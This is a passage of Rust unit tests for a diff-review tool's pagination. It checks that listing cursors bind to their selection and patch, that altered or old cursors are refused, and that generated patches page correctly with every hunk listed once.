        let hunk_page = hunks(&review, &Selection::All, &page(MIN_MAX_BYTES, None)).unwrap();
        let hunk_next = hunk_page["next_cursor"].as_str().unwrap().to_owned();
        let selection = selection_key("all", &[]);
        let altered = hunk_next.replace(
            &format!("{selection}-{}", &hunk_next[34..50]),
            &format!("{selection}-{}", "f".repeat(16)),
        );
        assert_ne!(altered, hunk_next);
        assert_eq!(
            refusal(hunks(
                &review,
                &Selection::All,
                &page(MIN_MAX_BYTES, Some(altered))
            )),
            engine_refusal
        );
        // The form of 0.11.1 and earlier, exactly as they wrote it for these listings.
        let old = |key: &str, item: usize, inner: usize| {
            format!(
                "{seal16}.{}.{item}.{inner}",
                &deep_diff_forge_core::sha256_hex(key.as_bytes())[..8]
            )
        };
        assert_eq!(
            refusal(outline(
                &review,
                &page(MIN_MAX_BYTES, Some(old("outline", item, inner)))
            )),
            old_refusal
        );
        assert_eq!(
            refusal(outline(
                &review,
                &page(MIN_MAX_BYTES, Some(old("outline", 0, 0)))
            )),
            old_refusal
        );
        for (selection, key) in [
            (Selection::All, "all".to_owned()),
            (
                Selection::Paths(vec!["src/lib.rs".into()]),
                "p:src/lib.rs".to_owned(),
            ),
        ] {
            assert_eq!(
                refusal(hunks(
                    &review,
                    &selection,
                    &page(MIN_MAX_BYTES, Some(old(&key, 0, 1)))
                )),
                old_refusal,
                "{key}"
            );
        }
        // Another patch is still named first: a released answer kept word for word.
        let x = review_of_one();
        assert_eq!(
            refusal(outline(&x, &page(MIN_MAX_BYTES, Some(next)))),
            "invalid cursor: it belongs to another patch"
        );
    }

    fn review_of_one() -> SealedReview {
        review("--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n")
    }

    /// A patch made from `seed`: up to twelve sections of up to four hunks, some of one path
    /// twice, with lines that raise different signals, so the risk order differs patch to patch.
    fn generated(seed: u64) -> String {
        use std::fmt::Write as _;
        const NAMES: [&str; 10] = [
            "src/a.rs",
            "src/b.rs",
            "tests/c.rs",
            "build.rs",
            "README.md",
            "src/d.py",
            "Cargo.toml",
            ".github/workflows/ci.yml",
            "src/e.sh",
            "src/f.rs",
        ];
        const LINES: [&str; 7] = [
            "let x = y.unwrap();",
            "panic!(\"boom\");",
            "assert!(true);",
            "os.system(x)",
            "plain text",
            "unsafe { f() }",
            "std::process::Command::new(\"sh\");",
        ];
        // Every fifth patch has a path and a line each larger than the smallest page, so a
        // page's first step is over its budget (round 2: the property held only for pages
        // within it).
        let long_path = format!("src/{}.rs", "p".repeat(1200));
        let long_line = "x".repeat(1500);
        let big = seed % 5 == 4;
        let mut state = seed;
        let mut next = |n: usize| {
            state = state
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            usize::try_from(state >> 33).unwrap() % n
        };
        let mut text = String::new();
        for _ in 0..=next(12) {
            let pick = next(NAMES.len() + 1);
            let path = if pick == NAMES.len() {
                if big { long_path.as_str() } else { NAMES[0] }
            } else {
                NAMES[pick]
            };
            let _ = write!(text, "--- a/{path}\n+++ b/{path}\n");
            let mut grown = 0;
            for h in 0..=next(4) {
                let start = 1 + 10 * h;
                let added = 1 + next(6);
                let _ = write!(
                    text,
                    "@@ -{start},2 +{},{} @@\n ctx\n",
                    start + grown,
                    added + 2
                );
                grown += added;
                for _ in 0..added {
                    let pick = next(LINES.len() + 1);
                    let line = if pick == LINES.len() {
                        if big { long_line.as_str() } else { LINES[0] }
                    } else {
                        LINES[pick]
                    };
                    let _ = writeln!(text, "+{line}");
                }
                text.push_str(" end\n");
            }
        }
        text
    }

    /// KI-277, the property: on one engine the pages of a listing put together are the listing
    /// of one page, every hunk once and in order, every file's entry starting once, and the last
    /// page says it is the last; over generated patches and several budgets, for the outline and
    /// for every hunk.
    #[test]
    fn pages_of_one_engine_list_every_item_once() {
        for seed in 0..40 {
            let review = review(&generated(seed));
            let whole = outline(&review, &page(MAX_MAX_BYTES, None)).unwrap();
            assert!(whole["next_cursor"].is_null());
            let flatten = |pages: &[Value]| {
                let (mut hunks, mut starts) = (Vec::new(), Vec::new());
                for answer in pages {
                    for file in answer["files"].as_array().unwrap() {
                        if file["first_hunk"] == 0 {
                            starts.push(file["path"].clone());
                        }
                        for hunk in file["hunks"].as_array().unwrap() {
                            hunks.push((file["path"].clone(), hunk["address"].clone()));
                        }
                    }
                }
                (hunks, starts)
            };
            let expected = flatten(std::slice::from_ref(&whole));
            let whole_hunks = hunks(&review, &Selection::All, &page(MAX_MAX_BYTES, None)).unwrap();
            let lines = |pages: &[Value]| {
                let mut out: Vec<(Value, Value)> = Vec::new();
                for answer in pages {
                    for hunk in answer["hunks"].as_array().unwrap() {
                        for line in hunk["lines"].as_array().unwrap() {
                            out.push((hunk["address"].clone(), line.clone()));
                        }
                    }
                }
                out
            };
            for max_bytes in [MIN_MAX_BYTES, 1500, 4096] {
                let (mut pages, mut cursor) = (Vec::new(), None);
                loop {
                    let answer = outline(&review, &page(max_bytes, cursor.clone())).unwrap();
                    cursor = answer["next_cursor"].as_str().map(str::to_owned);
                    pages.push(answer);
                    assert!(
                        pages.len() < MAX_PAGES,
                        "seed {seed}: the pages did not end"
                    );
                    if cursor.is_none() {
                        break;
                    }
                }
                assert_eq!(
                    flatten(&pages),
                    expected,
                    "seed {seed}, max_bytes {max_bytes}"
                );
                let (mut pages, mut cursor) = (Vec::new(), None);
                loop {
                    let answer =
                        hunks(&review, &Selection::All, &page(max_bytes, cursor.clone())).unwrap();
                    cursor = answer["next_cursor"].as_str().map(str::to_owned);
                    pages.push(answer);
                    assert!(
                        pages.len() < MAX_PAGES,
                        "seed {seed}: the pages did not end"
                    );
                    if cursor.is_none() {
                        break;
                    }
                }
                assert_eq!(
                    lines(&pages),
                    lines(std::slice::from_ref(&whole_hunks)),
                    "seed {seed}, max_bytes {max_bytes}"
                );
                assert_eq!(pages.last().unwrap()["remaining_hunks"], 0);
            }
        }
    }

    /// The selection key reads each name whole: `["a", "b"]` and `["a\nb"]` are two selections
    /// (before, the names were joined by a newline and shared a key), as are a path and an
    /// address with the same text, and the cursor of one is refused for the other.
    #[test]
    fn the_selection_key_tells_every_selection_apart() {
        assert_ne!(
            selection_key("p", &["a", "b"]),
            selection_key("p", &["a\nb"])
        );
        assert_ne!(selection_key("p", &["ab"]), selection_key("p", &["a", "b"]));
        assert_ne!(selection_key("p", &["x"]), selection_key("a", &["x"]));
        assert_ne!(selection_key("all", &[]), selection_key("outline", &[]));
        assert_eq!(selection_key("p", &["a", "b"]).len(), 16);
        let review = review(&patch());
        let two = Selection::Paths(vec!["src/f0.rs".into(), "src/f1.rs".into()]);
        let answer = hunks(&review, &two, &page(MIN_MAX_BYTES, None)).unwrap();
        let next = answer["next_cursor"].as_str().unwrap().to_owned();
        assert!(hunks(&review, &two, &page(MIN_MAX_BYTES, Some(next.clone()))).is_ok());
        let other = Selection::Paths(vec!["src/f1.rs".into(), "src/f0.rs".into()]);
        assert_eq!(
            refusal(hunks(&review, &other, &page(MIN_MAX_BYTES, Some(next)))),
            "invalid cursor: it belongs to another selection"
        );
    }

    /// Register KI-277, round 2 (VIEWS-A-H1): every component an engine part hashes moves it.
    /// Each variant of a two-file listing changes one component: the scorer's identity, a path
    /// (of a file with no hunks, where no address holds it), a score, a signal, a hunk's address,
    /// the order of two hunks, the number of hunks, the order of two files; and for a listing of
    /// hunks the scorer, an address, the order of two units and their number. Before, the engine
    /// parts held each hunk's ordinal and line count, not which hunk it was: Astra's fixture
    /// (two four-line hunks of one file) gave one digest in either order.
    #[test]
    fn every_component_of_an_engine_part_moves_it() {
        type Change = Box<dyn Fn(&mut Vec<Listed>)>;
        const SIGNALS: [&str; 2] = ["unwrap", "panic"];
        const OTHER: [&str; 2] = ["unwrap", "todo"];
        let base = || {
            vec![
                Listed {
                    path: "src/a.rs",
                    score: 7,
                    signals: &SIGNALS[..],
                    hunks: vec!["a0".into(), "a1".into()],
                },
                Listed {
                    path: "assets/b.png",
                    score: 3,
                    signals: &SIGNALS[..1],
                    hunks: vec![],
                },
            ]
        };
        let digest = |files: &[Listed]| outline_engine("scorer", files);
        let reference = digest(&base());
        assert_eq!(reference, digest(&base()), "deterministic");
        let variants: [(&str, Change); 8] = [
            ("path", Box::new(|f| f[1].path = "assets/c.png")),
            ("score", Box::new(|f| f[0].score = 8)),
            ("signal", Box::new(|f| f[0].signals = &OTHER[..])),
            ("address", Box::new(|f| f[0].hunks[1] = "a2".into())),
            ("hunk order", Box::new(|f| f[0].hunks.swap(0, 1))),
            ("hunk count", Box::new(|f| drop(f[0].hunks.pop()))),
            ("file order", Box::new(|f| f.swap(0, 1))),
            ("nothing else", Box::new(|_| {})),
        ];
        for (component, change) in &variants {
            let mut files = base();
            change(&mut files);
            if *component == "nothing else" {
                assert_eq!(digest(&files), reference);
            } else {
                assert_ne!(digest(&files), reference, "outline: {component}");
            }
        }
        assert_ne!(
            outline_engine("another scorer", &base()),
            reference,
            "outline: scorer"
        );
        let units = |addresses: &[&str]| units_engine("scorer", addresses.iter().copied());
        let reference = units(&["a0", "a1", "b0"]);
        assert_ne!(units(&["a0", "a2", "b0"]), reference, "hunks: address");
        assert_ne!(units(&["a1", "a0", "b0"]), reference, "hunks: order");
        assert_ne!(units(&["a0", "a1"]), reference, "hunks: count");
        assert_ne!(
            units_engine("another scorer", ["a0", "a1", "b0"]),
            reference,
            "hunks: scorer"
        );
        // Astra's fixture: one file, two four-line hunks; the listing of the hunks in the other
        // order has another engine part, on both views.
        let review = review(
            "--- a/f.rs\n+++ b/f.rs\n@@ -1,4 +1,4 @@\n a\n-b\n+B\n c\n d\n@@ -10,4 +10,4 @@\n w\n x\n-y\n+Y\n z\n",
        );
        let files = review.files();
        assert_eq!(files[0].patch_twin.hunks.len(), 2);
        let key = || selection_key("all", &[]);
        assert_ne!(
            units_binding(files, &[(0, 0), (0, 1)], key()).engine,
            units_binding(files, &[(0, 1), (0, 0)], key()).engine
        );
        let order = risk_order(&Scans::of(files));
        let mut listing = outline_listing(files, &order);
        let forward = outline_engine("scorer", &listing);
        listing[0].hunks.swap(0, 1);
        assert_ne!(outline_engine("scorer", &listing), forward);
    }

    /// Round 2 (VIEWS-A-M3): the selection key and the engine part of a cursor this engine mints
    /// are recomputed here from the returned listing alone (its paths, scores, signals and hunk
    /// addresses, read from one page of the whole outline and of all hunks), by the encoding the
    /// cursor's documentation states, and equal the cursor's fields.
    #[test]
    fn a_cursor_binds_the_listing_its_pages_return() {
        use deep_diff_forge_core::Sha256;
        let put = |hasher: &mut Sha256, bytes: &[u8]| {
            hasher.update(format!("{}:", bytes.len()).as_bytes());
            hasher.update(bytes);
        };
        let hex16 = |hasher: Sha256| hasher.finish_hex()[..16].to_owned();
        let start = |tag: &[u8]| {
            let mut hasher = Sha256::new();
            put(&mut hasher, tag);
            hasher
        };
        let review = review(&patch());
        let whole = outline(&review, &page(MAX_MAX_BYTES, None)).unwrap();
        let mut engine = start(b"deep-diff-forge.view-listing.2");
        put(
            &mut engine,
            deep_diff_forge_graph::scorer_sha256().as_bytes(),
        );
        for file in whole["files"].as_array().unwrap() {
            put(&mut engine, file["path"].as_str().unwrap().as_bytes());
            put(&mut engine, file["score"].to_string().as_bytes());
            let signals = file["signals"].as_array().unwrap();
            put(&mut engine, signals.len().to_string().as_bytes());
            for signal in signals {
                put(&mut engine, signal.as_str().unwrap().as_bytes());
            }
            let hunks = file["hunks"].as_array().unwrap();
            put(&mut engine, hunks.len().to_string().as_bytes());
            for hunk in hunks {
                put(&mut engine, hunk["address"].as_str().unwrap().as_bytes());
            }
        }
        let mut selection = start(b"deep-diff-forge.view-selection.1");
        put(&mut selection, b"outline");
        let expected = format!("{}-{}", hex16(selection), hex16(engine));
        let first = outline(&review, &page(MIN_MAX_BYTES, None)).unwrap();
        let cursor = first["next_cursor"].as_str().unwrap();
        assert_eq!(cursor.split('.').nth(1), Some(expected.as_str()), "outline");
        let all = hunks(&review, &Selection::All, &page(MAX_MAX_BYTES, None)).unwrap();
        let mut engine = start(b"deep-diff-forge.view-listing.2");
        put(
            &mut engine,
            deep_diff_forge_graph::scorer_sha256().as_bytes(),
        );
        for hunk in all["hunks"].as_array().unwrap() {
            put(&mut engine, hunk["address"].as_str().unwrap().as_bytes());
        }
        let mut selection = start(b"deep-diff-forge.view-selection.1");
        put(&mut selection, b"all");
        let expected = format!("{}-{}", hex16(selection), hex16(engine));
        let first = hunks(&review, &Selection::All, &page(MIN_MAX_BYTES, None)).unwrap();
        let cursor = first["next_cursor"].as_str().unwrap();
        assert_eq!(cursor.split('.').nth(1), Some(expected.as_str()), "hunks");
    }

    /// Round 2 (Vesper H1, stated): a cursor is a position, not a proof of what was read. A
    /// genuine cursor whose position is altered to another one inside the listing is served from
    /// there (a later file: the files before it are not listed; the last file: its page says it is
    /// the last); a position past the listing is refused. The client that alters its own cursor
    /// changes only what it is itself shown.
    #[test]
    fn an_altered_position_inside_the_listing_is_served_from_there() {
        let review = review(&patch());
        let first = outline(&review, &page(MIN_MAX_BYTES, None)).unwrap();
        let next = first["next_cursor"].as_str().unwrap();
        let prefix = next.rsplitn(3, '.').nth(2).unwrap();
        let files = review.files().len();
        let at = |item: usize| {
            outline(
                &review,
                &page(MAX_MAX_BYTES, Some(format!("{prefix}.{item}.0"))),
            )
        };
        let whole = outline(&review, &page(MAX_MAX_BYTES, None)).unwrap();
        let later = at(3).unwrap();
        assert_eq!(later["files"][0]["path"], whole["files"][3]["path"]);
        assert_eq!(later["files"].as_array().unwrap().len(), files - 3);
        let last = at(files - 1).unwrap();
        assert!(last["next_cursor"].is_null());
        assert_eq!(
            at(files).unwrap_err().to_string(),
            "invalid cursor: its position is outside the selection"
        );
    }

    /// Closing 2: every address a page or a listing computes from its file's prefix is the
    /// address the documents print (`PatchHunk::address`), bit for bit, for every hunk of the
    /// generated corpus, on both views' listings.
    #[test]
    fn listing_addresses_are_the_printed_addresses() {
        for seed in 0..40 {
            let review = review(&generated(seed));
            let files = review.files();
            let mut units = Vec::new();
            for (f, file) in files.iter().enumerate() {
                let expected: Vec<String> = file
                    .patch_twin
                    .hunks
                    .iter()
                    .map(|hunk| hunk.address(&file.path))
                    .collect();
                assert_eq!(file_addresses(file), expected, "seed {seed}, {}", file.path);
                units.extend((0..file.patch_twin.hunks.len()).map(|h| (f, h)));
            }
            units.reverse();
            let expected: Vec<String> = units
                .iter()
                .map(|&(f, h)| files[f].patch_twin.hunks[h].address(&files[f].path))
                .collect();
            assert_eq!(unit_addresses(files, &units), expected, "seed {seed}");
        }
    }

    /// Closing 2 (Vesper, VIEWS-V-R2-M1): an outline's cost follows the patch's bytes, not its
    /// path length times its number of hunks. One file of 4,000 one-line hunks under a 32,768-byte
    /// path against the same hunks under a 64-byte path: the patch is about 2.5 times larger, and
    /// the outline may take at most 10 times as long (each address hashing the path again made it
    /// about 240 times on the release binary).
    #[test]
    #[expect(
        clippy::disallowed_methods,
        reason = "test: a ratio of two timings of one process"
    )]
    fn an_outline_costs_the_patch_not_path_times_hunks() {
        use std::fmt::Write as _;
        let patch = |path: &str| {
            let mut text = format!("--- a/{path}\n+++ b/{path}\n");
            for h in 0..4000 {
                let start = 1 + 10 * h;
                let _ = write!(text, "@@ -{start},3 +{start},3 @@\n a\n-b{h}\n+c{h}\n z\n");
            }
            text
        };
        let short = patch(&format!("src/{}.rs", "s".repeat(57)));
        let long = patch(&format!("src/{}.rs", "l".repeat(32_761)));
        let time = |text: &str| {
            let review = review(text);
            (0..3)
                .map(|_| {
                    let started = std::time::Instant::now();
                    outline(&review, &page(MIN_MAX_BYTES, None)).unwrap();
                    started.elapsed()
                })
                .min()
                .unwrap()
        };
        let (fast, slow) = (time(&short), time(&long));
        let bytes = long.len() / short.len();
        assert!(bytes <= 3, "{bytes}");
        assert!(
            slow < fast * 10,
            "a {} byte patch took {slow:?}, a {} byte one {fast:?}",
            long.len(),
            short.len()
        );
    }

    /// Closing 2 (Astra, VIEWS-A-R2-M1): an outline file with no hunks is a step by itself. A
    /// mode-only patch under a 1,386-byte path, at the smallest budget: one file, no hunks,
    /// `over_budget: true`, and no next cursor.
    #[test]
    fn a_file_with_no_hunks_is_a_step_by_itself() {
        let path = format!("src/{}.sh", "m".repeat(1379));
        assert_eq!(path.len(), 1386);
        let review = review(&format!(
            "diff --git a/{path} b/{path}\nold mode 100644\nnew mode 100755\n"
        ));
        let answer = outline(&review, &page(MIN_MAX_BYTES, None)).unwrap();
        let files = answer["files"].as_array().unwrap();
        assert_eq!(files.len(), 1, "{answer}");
        assert_eq!(files[0]["hunk_count"], 0);
        assert_eq!(files[0]["hunks"], json!([]));
        assert_eq!(answer["over_budget"], true);
        assert!(answer["next_cursor"].is_null());
    }
}
